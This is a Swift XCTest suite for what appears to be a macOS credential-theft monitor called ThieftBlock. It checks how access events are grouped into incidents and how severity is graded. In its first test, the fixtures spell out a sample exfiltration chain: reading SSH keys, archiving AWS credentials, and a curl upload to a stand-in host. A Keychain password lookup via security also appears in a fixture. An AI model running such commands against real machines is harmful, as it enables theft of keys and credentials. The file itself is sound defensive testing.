import XCTest
@testable import ThieftBlock

final class BehavioralIncidentTests: XCTestCase {
    private let appleSig = CodeSignatureSummary(
        isSigned: true,
        isValid: true,
        isApplePlatformBinary: true,
        bundleID: "com.apple.system"
    )

    private let dockerSig = CodeSignatureSummary(
        isSigned: true,
        isValid: true,
        isApplePlatformBinary: false,
        bundleID: "com.docker.docker",
        teamID: "9BNSXJN65R",
        cdHash: "cdhash:docker-backend-v1"
    )

    private let pythonSig = CodeSignatureSummary(
        isSigned: true,
        isValid: true,
        isApplePlatformBinary: false,
        bundleID: "org.python.python",
        teamID: "BMM5U3QVKW",
        cdHash: "cdhash:python312"
    )

    func testMultiVaultArchiveDecoyAndNetworkBurstProducesSingleExpandableIncident() throws {
        let base = Date(timeIntervalSince1970: 1_766_500_000)
        let terminalAnc = AncestorProcess(
            pid: 400,
            name: "Terminal",
            executablePath: "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal",
            startTimeMicroseconds: 1_766_490_000_000_000
        )
        let interactiveZsh = AncestorProcess(
            pid: 450,
            name: "zsh",
            executablePath: "/bin/zsh",
            scriptPath: nil,
            startTimeMicroseconds: 1_766_490_100_000_000,
            isInteractiveShell: true
        )
        let scriptRoot = AncestorProcess(
            pid: 5100,
            name: "bash",
            executablePath: "/bin/bash",
            scriptPath: "/tmp/collect.sh",
            startTimeMicroseconds: 1_766_500_000_100_000,
            isInteractiveShell: false
        )
        let chain = [terminalAnc, interactiveZsh, scriptRoot]

        let sshRead = AccessEvent(
            timestamp: base.addingTimeInterval(1),
            actor: ProcessInfoRecord(
                pid: 5101,
                ppid: 5100,
                executablePath: "/bin/cat",
                processName: "cat",
                arguments: ["/bin/cat", "/Users/test/.ssh/id_ed25519"],
                ancestry: chain,
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_500_001_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys (.ssh)",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_ed25519",
            operation: "reads",
            verdict: .stopped,
            threatKind: .shellOrScriptSecretAccess,
            reason: "Script read SSH key",
            detectionLayer: "EVFILT_PROC/Exec",
            intervention: .killSent
        )

        let decoyHit = AccessEvent(
            timestamp: base.addingTimeInterval(2),
            actor: ProcessInfoRecord(
                pid: 5102,
                ppid: 5100,
                executablePath: "/bin/cat",
                processName: "cat",
                arguments: ["/bin/cat", "/Users/test/.aws-prod-canary/credentials"],
                ancestry: chain,
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_500_002_000_000
            ),
            vaultID: "canary.honeypot",
            vaultName: "Canary Decoy",
            vaultCategory: .canaryTrap,
            touchedPath: "/Users/test/.aws-prod-canary/credentials",
            operation: "open file observed",
            verdict: .alertOnly,
            threatKind: .canaryTripwire,
            reason: "Touched decoy canary",
            detectionLayer: "VNode/libproc",
            intervention: .alertOnly
        )

        let interleavedSafari1 = AccessEvent(
            timestamp: base.addingTimeInterval(2.5),
            actor: ProcessInfoRecord(
                pid: 900,
                ppid: 1,
                executablePath: "/Applications/Safari.app/Contents/MacOS/Safari",
                processName: "Safari",
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_400_000_000_000
            ),
            vaultID: "browser.safari",
            vaultName: "Safari",
            vaultCategory: .browser,
            touchedPath: "/Users/test/Library/Cookies/Cookies.binarycookies",
            verdict: .allowed,
            threatKind: .ownerAccess,
            reason: "Verified Safari owner",
            detectionLayer: "VNode/libproc"
        )

        let archiveStep = AccessEvent(
            timestamp: base.addingTimeInterval(3),
            actor: ProcessInfoRecord(
                pid: 5103,
                ppid: 5100,
                executablePath: "/usr/bin/tar",
                processName: "tar",
                arguments: ["/usr/bin/tar", "-czf", "/tmp/stage.tgz", "/Users/test/.aws/credentials"],
                ancestry: chain,
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_500_003_000_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS & S3 Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            operation: "reads",
            verdict: .stopped,
            threatKind: .shellOrScriptSecretAccess,
            reason: "Archived AWS credentials",
            detectionLayer: "EVFILT_PROC/Exec",
            intervention: .killSent
        )

        let networkStep = AccessEvent(
            timestamp: base.addingTimeInterval(4),
            actor: ProcessInfoRecord(
                pid: 5104,
                ppid: 5100,
                executablePath: "/usr/bin/curl",
                processName: "curl",
                arguments: [
                    "/usr/bin/curl",
                    "-H", "Authorization: Bearer super-secret-live-token",
                    "-F", "file=@/tmp/stage.tgz",
                    "https://example.invalid/drop"
                ],
                ancestry: chain,
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_500_004_000_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS & S3 Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            operation: "transfers",
            verdict: .held,
            threatKind: .heuristicDataLeak,
            reason: "Outbound upload command",
            detectionLayer: "CLI Guard",
            isProcessCurrentlyHeld: true,
            intervention: .suspended
        )

        // Newest-first feed as stored in ProtectionCoordinator.accessLog
        let newestFirstFeed = [networkStep, archiveStep, interleavedSafari1, decoyHit, sshRead]

        let items = AccessLogGrouping.timeline(
            events: newestFirstFeed,
            markers: [],
            groupByApp: true,
            correlateIncidents: true
        )
        XCTAssertEqual(items.count, 2, "Burst should become one expandable incident while keeping Safari separate")

        guard case .incident(let incident) = items[0] else {
            return XCTFail("Expected leading item to be a correlated incident")
        }
        guard case .single(let safariSingle) = items[1] else {
            return XCTFail("Expected single interleaved Safari allowed access to remain intact")
        }
        XCTAssertEqual(safariSingle.id, interleavedSafari1.id)

        // Original events remain intact in newest-first order
        XCTAssertEqual(incident.events, [networkStep, archiveStep, decoyHit, sshRead])
        XCTAssertEqual(incident.severity, .high)
        XCTAssertEqual(incident.pendingHeldCount, 1)
        XCTAssertEqual(incident.primaryEvent.id, networkStep.id)
        XCTAssertEqual(incident.distinctVaultIDs.count, 3)
        XCTAssertTrue(incident.hasDecoyHit)
        XCTAssertTrue(incident.hasArchiveActivity)
        XCTAssertTrue(incident.hasNetworkObservation)
        XCTAssertEqual(incident.actorTitle(lang: .english), "bash (collect.sh)")

        let signalKinds = Set(incident.signals.map(\.kind))
        XCTAssertTrue(signalKinds.contains(.correlationBasis))
        XCTAssertTrue(signalKinds.contains(.distinctVaults))
        XCTAssertTrue(signalKinds.contains(.decoyHit))
        XCTAssertTrue(signalKinds.contains(.archiveActivity))
        XCTAssertTrue(signalKinds.contains(.networkObservation))
        XCTAssertTrue(signalKinds.contains(.evidenceBreakdown))

        // Bilingual explanations & non-overclaiming language
        for lang in [ResolvedLanguage.english, .polish] {
            let report = incident.formattedIncidentReport(lang: lang)
            XCTAssertFalse(report.contains("super-secret-live-token"), "Report must respect secret redaction")
            XCTAssertTrue(report.contains("<REDACTED>"))
            XCTAssertTrue(report.contains("collect.sh"))
        }
        let netDetailEN = try XCTUnwrap(incident.signals.first { $0.kind == .networkObservation }?.detail(lang: .english))
        XCTAssertTrue(netDetailEN.contains("do not confirm data left the Mac"))
        let evidenceEN = try XCTUnwrap(incident.signals.first { $0.kind == .evidenceBreakdown }?.detail(lang: .english))
        XCTAssertTrue(evidenceEN.contains("do not prove a read was prevented"))

        // Feed row collapse & expansion
        let collapsedRows = AccessLogFeedRow.rows(for: items, expandedFolderIDs: [], expandedIncidentIDs: [])
        XCTAssertEqual(collapsedRows.map(\.id), [.incident(incident.id), .event(interleavedSafari1.id)])

        let expandedRows = AccessLogFeedRow.rows(for: items, expandedFolderIDs: [], expandedIncidentIDs: [incident.id])
        XCTAssertEqual(
            expandedRows.map(\.id),
            [
                .incident(incident.id),
                .event(networkStep.id),
                .event(archiveStep.id),
                .event(decoyHit.id),
                .event(sshRead.id),
                .event(interleavedSafari1.id)
            ]
        )
    }

    func testPIDReuseAndChangedCodeIdentityDoNotMergeOrInflateSeverity() throws {
        let base = Date(timeIntervalSince1970: 1_766_510_000)

        // Same PID 4242, same binary, but distinct kernel birth timestamps (PID reuse)
        let firstGeneration = AccessEvent(
            timestamp: base,
            actor: ProcessInfoRecord(
                pid: 4242,
                executablePath: "/bin/cat",
                processName: "cat",
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_510_000_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_rsa",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watch Only"
        )
        let reusedPIDGeneration = AccessEvent(
            timestamp: base.addingTimeInterval(1.0),
            actor: ProcessInfoRecord(
                pid: 4242,
                executablePath: "/bin/cat",
                processName: "cat",
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_510_001_000_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watch Only"
        )

        let incidents = IncidentCorrelator.correlate(events: [reusedPIDGeneration, firstGeneration])
        XCTAssertTrue(incidents.isEmpty, "Recycled PID with a new birth timestamp must not correlate")

        // Same PID and birth timestamp, but different code digest (binary replaced on disk before exec)
        let unsignedA = AccessEvent(
            timestamp: base,
            actor: ProcessInfoRecord(
                pid: 6000,
                executablePath: "/tmp/helper",
                processName: "helper",
                codeSignature: CodeSignatureSummary(isSigned: false, isValid: false, cdHash: "sha256:aaaa1111"),
                startTimeMicroseconds: 1_766_510_000_500_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_ed25519",
            verdict: .stopped,
            threatKind: .unauthorizedVaultAccess,
            reason: "Stopped"
        )
        let unsignedReplaced = AccessEvent(
            timestamp: base.addingTimeInterval(0.5),
            actor: ProcessInfoRecord(
                pid: 6000,
                executablePath: "/tmp/helper",
                processName: "helper",
                codeSignature: CodeSignatureSummary(isSigned: false, isValid: false, cdHash: "sha256:bbbb2222"),
                startTimeMicroseconds: 1_766_510_000_500_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            verdict: .stopped,
            threatKind: .unauthorizedVaultAccess,
            reason: "Stopped"
        )
        XCTAssertTrue(
            IncidentCorrelator.correlate(events: [unsignedReplaced, unsignedA]).isEmpty,
            "Different code digests must never merge even on matching PID and birth timestamp"
        )

        // Legacy decoded record without startTimeMicroseconds remains backward-compatible and unmerged
        let legacyJSON = """
        {
          "pid": 4242,
          "ppid": 1,
          "uid": 501,
          "executablePath": "/bin/cat",
          "processName": "cat",
          "arguments": ["/bin/cat"],
          "suspiciousFlags": [],
          "ancestry": [],
          "codeSignature": {
            "isSigned": true,
            "isValid": true,
            "isApplePlatformBinary": true,
            "isAdHoc": false
          }
        }
        """.data(using: .utf8)!
        let decodedLegacyActor = try JSONDecoder().decode(ProcessInfoRecord.self, from: legacyJSON)
        XCTAssertNil(decodedLegacyActor.startTimeMicroseconds)
        let legacyEvent = AccessEvent(
            timestamp: base.addingTimeInterval(2.0),
            actor: decodedLegacyActor,
            vaultID: "shell.kube",
            vaultName: "Kubernetes",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.kube/config",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Legacy Watch Only"
        )
        XCTAssertTrue(IncidentCorrelator.correlate(events: [legacyEvent, reusedPIDGeneration]).isEmpty)
    }

    func testUnrelatedSiblingsUnderInteractiveShellOrIDEAndUnconfirmedAtimeStaySeparate() {
        let base = Date(timeIntervalSince1970: 1_766_520_000)
        let interactiveShell = AncestorProcess(
            pid: 1200,
            name: "zsh",
            executablePath: "/bin/zsh",
            scriptPath: nil,
            startTimeMicroseconds: 1_766_519_000_000_000,
            isInteractiveShell: true
        )

        // Two separate user commands typed in the same interactive zsh tab
        let userCmd1 = AccessEvent(
            timestamp: base,
            actor: ProcessInfoRecord(
                pid: 1201,
                ppid: 1200,
                executablePath: "/bin/cat",
                processName: "cat",
                arguments: ["cat", "/Users/test/.ssh/id_ed25519"],
                ancestry: [interactiveShell],
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_520_000_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_ed25519",
            verdict: .held,
            threatKind: .shellOrScriptSecretAccess,
            reason: "Held"
        )
        let userCmd2 = AccessEvent(
            timestamp: base.addingTimeInterval(3),
            actor: ProcessInfoRecord(
                pid: 1202,
                ppid: 1200,
                executablePath: "/usr/bin/tar",
                processName: "tar",
                arguments: ["tar", "-czf", "/tmp/backup.tgz", "/Users/test/.aws/credentials"],
                ancestry: [interactiveShell],
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_520_003_000_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            verdict: .held,
            threatKind: .shellOrScriptSecretAccess,
            reason: "Held"
        )

        XCTAssertTrue(
            IncidentCorrelator.correlate(events: [userCmd2, userCmd1]).isEmpty,
            "Independent commands typed in an interactive shell must not merge or combine severity"
        )

        // Two unrelated tools spawned by the same multi-tenant IDE host
        let ideParent = AncestorProcess(
            pid: 3300,
            name: "Code Helper (Plugin)",
            executablePath: "/Applications/Visual Studio Code.app/Contents/Frameworks/Code Helper (Plugin).app/Contents/MacOS/Code Helper (Plugin)",
            startTimeMicroseconds: 1_766_515_000_000_000
        )
        let ideChildGit = AccessEvent(
            timestamp: base.addingTimeInterval(4),
            actor: ProcessInfoRecord(
                pid: 3301,
                ppid: 3300,
                executablePath: "/usr/bin/git",
                processName: "git",
                ancestry: [ideParent],
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_520_004_000_000
            ),
            vaultID: "shell.tokens",
            vaultName: "Developer Tokens",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.git-credentials",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watched"
        )
        let ideChildPython = AccessEvent(
            timestamp: base.addingTimeInterval(5),
            actor: ProcessInfoRecord(
                pid: 3302,
                ppid: 3300,
                executablePath: "/opt/homebrew/bin/python3",
                processName: "python3",
                ancestry: [ideParent],
                codeSignature: pythonSig,
                startTimeMicroseconds: 1_766_520_005_000_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/config",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watched"
        )
        XCTAssertTrue(
            IncidentCorrelator.correlate(events: [ideChildPython, ideChildGit]).isEmpty,
            "Unrelated child executables under a multi-tenant IDE host must stay separate"
        )

        // Unconfirmed APFS access-time timestamp hint must not correlate
        let unconfirmedAtime = AccessEvent(
            timestamp: base.addingTimeInterval(5.2),
            actor: ProcessInfoRecord(pid: 0, executablePath: "", processName: "Unknown reader"),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            operation: "access time changed",
            verdict: .alertOnly,
            threatKind: .unauthorizedVaultAccess,
            reason: "Access time changed. Reader unknown.",
            detectionLayer: "APFS Atime Sentinel",
            intervention: .alertOnly
        )
        XCTAssertFalse(IncidentCorrelator.isEligibleForCorrelation(unconfirmedAtime))
    }

    func testRepeatedOpensAndDockerStyleSiblingHelperBurstDoNotInflateSeverity() throws {
        let base = Date(timeIntervalSince1970: 1_766_530_000)

        // 1. Repeated opens of 5 files inside the same vault by one verified Python process
        let repeatedOpens: [AccessEvent] = (0..<5).reversed().map { i in
            AccessEvent(
                timestamp: base.addingTimeInterval(TimeInterval(i)),
                actor: ProcessInfoRecord(
                    pid: 7700,
                    executablePath: "/opt/homebrew/bin/python3",
                    processName: "python3",
                    arguments: ["python3", "check_keys.py"],
                    codeSignature: pythonSig,
                    startTimeMicroseconds: 1_766_530_000_000_000
                ),
                vaultID: "shell.ssh",
                vaultName: "SSH Keys (.ssh)",
                vaultCategory: .shellCredential,
                touchedPath: "/Users/test/.ssh/key_\(i)",
                operation: "open file observed",
                verdict: .watched,
                threatKind: .unauthorizedVaultAccess,
                reason: "Watch Only",
                detectionLayer: "VNode/libproc"
            )
        }
        let repeatIncidents = IncidentCorrelator.correlate(events: repeatedOpens)
        XCTAssertEqual(repeatIncidents.count, 1)
        let repeatInc = try XCTUnwrap(repeatIncidents.first)
        XCTAssertEqual(repeatInc.events.count, 5)
        XCTAssertEqual(repeatInc.distinctVaultIDs, ["shell.ssh"])
        XCTAssertEqual(repeatInc.severity, .low, "Repeated opens in one vault must not inflate severity")
        XCTAssertTrue(repeatInc.signals.contains { $0.kind == .singleVaultRepeat })

        // 2. Docker-style burst of 8 short-lived sibling helper invocations under com.docker.backend
        let dockerBackendBirth: UInt64 = 1_766_500_888_000_000
        let dockerAncestor = AncestorProcess(
            pid: 89969,
            name: "com.docker.backend",
            executablePath: "/Applications/Docker.app/Contents/MacOS/com.docker.backend",
            startTimeMicroseconds: dockerBackendBirth
        )
        let credHelperSig = CodeSignatureSummary(
            isSigned: true,
            isValid: true,
            bundleID: "com.docker.docker",
            teamID: "9BNSXJN65R",
            cdHash: "cdhash:docker-cred-osxkeychain"
        )

        var dockerBurst: [AccessEvent] = []
        for idx in (0..<8).reversed() {
            let helperPID = Int32(90100 + idx)
            let credHelperAnc = AncestorProcess(
                pid: helperPID - 50,
                name: "docker-credential-osxkeychain",
                executablePath: "/Applications/Docker.app/Contents/Resources/bin/docker-credential-osxkeychain",
                startTimeMicroseconds: dockerBackendBirth + UInt64(idx * 10_000)
            )
            let ev = AccessEvent(
                timestamp: base.addingTimeInterval(10 + Double(idx) * 0.25),
                actor: ProcessInfoRecord(
                    pid: helperPID,
                    ppid: credHelperAnc.pid,
                    executablePath: "/usr/bin/security",
                    processName: "security",
                    arguments: ["/usr/bin/security", "find-generic-password", "-s", "Docker Desktop", "-w"],
                    ancestry: [dockerAncestor, credHelperAnc],
                    codeSignature: credHelperSig.isApplePlatformBinary ? credHelperSig : appleSig,
                    startTimeMicroseconds: dockerBackendBirth + UInt64(idx * 10_000 + 2_000)
                ),
                vaultID: "pm.keychain",
                vaultName: "macOS Keychain",
                vaultCategory: .passwordManager,
                touchedPath: "Keychain lookup (Docker Desktop)",
                operation: "executes",
                verdict: .held,
                threatKind: .keychainCLIDump,
                reason: "Keychain lookup",
                detectionLayer: "CLI Guard",
                isProcessCurrentlyHeld: idx == 7,
                intervention: idx == 7 ? .suspended : .exited
            )
            dockerBurst.append(ev)
        }

        let dockerIncidents = IncidentCorrelator.correlate(events: dockerBurst)
        XCTAssertEqual(dockerIncidents.count, 1, "Docker sibling helper burst must collapse into one incident")
        let dockerInc = try XCTUnwrap(dockerIncidents.first)
        XCTAssertEqual(dockerInc.events.count, 8)
        XCTAssertEqual(dockerInc.distinctPIDs.count, 8)
        XCTAssertEqual(dockerInc.anchor.anchorPID, 89969)
        XCTAssertEqual(dockerInc.actorTitle(lang: .english), "com.docker.backend")
        XCTAssertEqual(dockerInc.severity, .low, "Burst of sibling helpers on a single vault must stay low severity")
    }

    func testOrdinaryBackupsAndLocalSyncDoNotInflateSeverityOrMisclassifyNetwork() throws {
        let base = Date(timeIntervalSince1970: 1_766_540_000)
        let backupdSig = CodeSignatureSummary(
            isSigned: true,
            isValid: true,
            isApplePlatformBinary: true,
            bundleID: "com.apple.backupd"
        )
        let backupdBirth: UInt64 = 1_766_539_000_000_000

        // 1. Routine allowed owner/daemon events never produce incidents
        let allowedBackupEvents = (0..<3).reversed().map { idx in
            AccessEvent(
                timestamp: base.addingTimeInterval(Double(idx)),
                actor: ProcessInfoRecord(
                    pid: 310,
                    ppid: 1,
                    executablePath: "/System/Library/CoreServices/backupd.bundle/Contents/Resources/backupd",
                    processName: "backupd",
                    codeSignature: backupdSig,
                    startTimeMicroseconds: backupdBirth
                ),
                vaultID: "pm.keychain",
                vaultName: "macOS Keychain",
                vaultCategory: .passwordManager,
                touchedPath: "/Users/test/Library/Keychains/login.keychain-db",
                verdict: .allowed,
                threatKind: .ownerAccess,
                reason: "Allowed system backup",
                detectionLayer: "VNode/libproc"
            )
        }
        XCTAssertTrue(IncidentCorrelator.correlate(events: allowedBackupEvents).isEmpty)

        // 2. Watch Only observations of verified macOS backupd across 3 custom vaults stay .low severity
        let watchedCustomVaults = ["custom.finance", "custom.tax", "custom.contracts"]
        let watchedBackupEvents = watchedCustomVaults.enumerated().reversed().map { idx, vaultID in
            AccessEvent(
                timestamp: base.addingTimeInterval(10 + Double(idx)),
                actor: ProcessInfoRecord(
                    pid: 310,
                    ppid: 1,
                    executablePath: "/System/Library/CoreServices/backupd.bundle/Contents/Resources/backupd",
                    processName: "backupd",
                    codeSignature: backupdSig,
                    startTimeMicroseconds: backupdBirth
                ),
                vaultID: vaultID,
                vaultName: "Custom \(idx)",
                vaultCategory: .custom,
                touchedPath: "/Users/test/Documents/Vault\(idx)/file.pdf",
                verdict: .watched,
                threatKind: .unauthorizedVaultAccess,
                reason: "Watch Only custom vault",
                detectionLayer: "VNode/libproc"
            )
        }
        let backupIncidents = IncidentCorrelator.correlate(events: watchedBackupEvents)
        XCTAssertEqual(backupIncidents.count, 1)
        let backupIncident = try XCTUnwrap(backupIncidents.first)
        XCTAssertTrue(backupIncident.isVerifiedSystemService)
        XCTAssertEqual(backupIncident.severity, .low, "Verified macOS backup service must not inflate severity")
        XCTAssertTrue(backupIncident.signals.contains { $0.kind == .systemServiceContext })

        // 3. Local rsync copy to /Volumes/ExternalBackup and tar extraction (`-xf`) do not trigger network or archive creation signals
        let backupScriptAnc = AncestorProcess(
            pid: 9800,
            name: "bash",
            executablePath: "/bin/bash",
            scriptPath: "/Users/test/bin/local-backup.sh",
            startTimeMicroseconds: 1_766_540_100_000_000,
            isInteractiveShell: false
        )
        let localRsync = AccessEvent(
            timestamp: base.addingTimeInterval(20),
            actor: ProcessInfoRecord(
                pid: 9801,
                ppid: 9800,
                executablePath: "/usr/bin/rsync",
                processName: "rsync",
                arguments: ["/usr/bin/rsync", "-a", "/Users/test/.ssh/", "/Volumes/ExternalBackup/ssh/"],
                ancestry: [backupScriptAnc],
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_540_101_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_ed25519",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watched local rsync"
        )
        let tarExtract = AccessEvent(
            timestamp: base.addingTimeInterval(21),
            actor: ProcessInfoRecord(
                pid: 9802,
                ppid: 9800,
                executablePath: "/usr/bin/tar",
                processName: "tar",
                arguments: ["/usr/bin/tar", "-xf", "/Volumes/ExternalBackup/restore.tar"],
                ancestry: [backupScriptAnc],
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_540_102_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/known_hosts",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watched tar extract"
        )
        let localBackupInc = try XCTUnwrap(IncidentCorrelator.correlate(events: [tarExtract, localRsync]).first)
        XCTAssertFalse(localBackupInc.hasNetworkObservation, "Local /Volumes rsync copy must not be flagged as remote network activity")
        XCTAssertFalse(localBackupInc.hasArchiveActivity, "tar -xf extraction must not be flagged as archive creation")
        XCTAssertEqual(localBackupInc.severity, .low)
    }

    @MainActor
    func testCorrelationIsObservationOnlySendsNoProcessSignalsAndRespectsPurge() throws {
        let tempDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("ThieftBlock-INC-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let interceptor = ProcessInterceptor()
        let coordinator = ProtectionCoordinator(
            homeDirectory: tempDir.path,
            storageDirectory: tempDir.appendingPathComponent("storage", isDirectory: true),
            interceptor: interceptor,
            autoStartMonitoring: false
        )

        // Spawn a real live child process and ensure correlating a high-severity burst referencing its PID
        // never suspends or terminates the process.
        let child = Process()
        child.executableURL = URL(fileURLWithPath: "/bin/sleep")
        child.arguments = ["30"]
        try child.run()
        let livePID = child.processIdentifier
        defer {
            if child.isRunning { child.terminate() }
        }

        let stamp = try XCTUnwrap(ProcessInspector.queryActivityStamp(for: livePID))
        let birthUs = stamp.startSec * 1_000_000 + stamp.startUsec
        let now = Date()

        for (offset, vault) in [(0.0, "shell.ssh"), (1.0, "shell.aws"), (2.0, "canary.honeypot")] {
            let ev = AccessEvent(
                timestamp: now.addingTimeInterval(offset),
                actor: ProcessInfoRecord(
                    pid: livePID,
                    executablePath: "/bin/sleep",
                    processName: "sleep",
                    codeSignature: appleSig,
                    startTimeMicroseconds: birthUs
                ),
                vaultID: vault,
                vaultName: vault,
                vaultCategory: vault == "canary.honeypot" ? .canaryTrap : .shellCredential,
                touchedPath: "\(tempDir.path)/\(vault)",
                verdict: .watched,
                threatKind: vault == "canary.honeypot" ? .canaryTripwire : .unauthorizedVaultAccess,
                reason: "Watch Only observation"
            )
            coordinator.ingestDetectedEvent(ev)
        }

        let timeline = AccessLogGrouping.timeline(
            events: coordinator.accessLog,
            markers: coordinator.activityMarkers,
            groupByApp: true,
            correlateIncidents: true
        )
        let incidents = timeline.compactMap { item -> BehavioralIncident? in
            if case .incident(let inc) = item { return inc }
            return nil
        }
        XCTAssertEqual(incidents.count, 1)
        XCTAssertEqual(incidents.first?.severity, .high)

        // Live process must remain completely untouched (running, unsuspended)
        XCTAssertTrue(child.isRunning)
        XCTAssertFalse(interceptor.isProcessSuspended(pid: livePID))
        XCTAssertTrue(interceptor.currentlyHeldPIDs().isEmpty)

        // Bounded time window: events > 45s apart split into distinct incidents
        let laterBurst1 = AccessEvent(
            timestamp: now.addingTimeInterval(120),
            actor: ProcessInfoRecord(
                pid: livePID,
                executablePath: "/bin/sleep",
                processName: "sleep",
                codeSignature: appleSig,
                startTimeMicroseconds: birthUs
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/ssh1",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Later burst 1"
        )
        let laterBurst2 = AccessEvent(
            timestamp: now.addingTimeInterval(122),
            actor: ProcessInfoRecord(
                pid: livePID,
                executablePath: "/bin/sleep",
                processName: "sleep",
                codeSignature: appleSig,
                startTimeMicroseconds: birthUs
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/ssh2",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Later burst 2"
        )
        coordinator.ingestDetectedEvent(laterBurst1)
        coordinator.ingestDetectedEvent(laterBurst2)

        let splitIncidents = IncidentCorrelator.correlate(events: coordinator.accessLog)
        XCTAssertEqual(splitIncidents.count, 2, "Observations separated by more than the bounded gap window must form separate incidents")

        // Purging the activity log removes all correlated events cleanly
        coordinator.purgeActivityLog()
        XCTAssertTrue(coordinator.accessLog.isEmpty)
        XCTAssertTrue(IncidentCorrelator.correlate(events: coordinator.accessLog).isEmpty)
    }
}
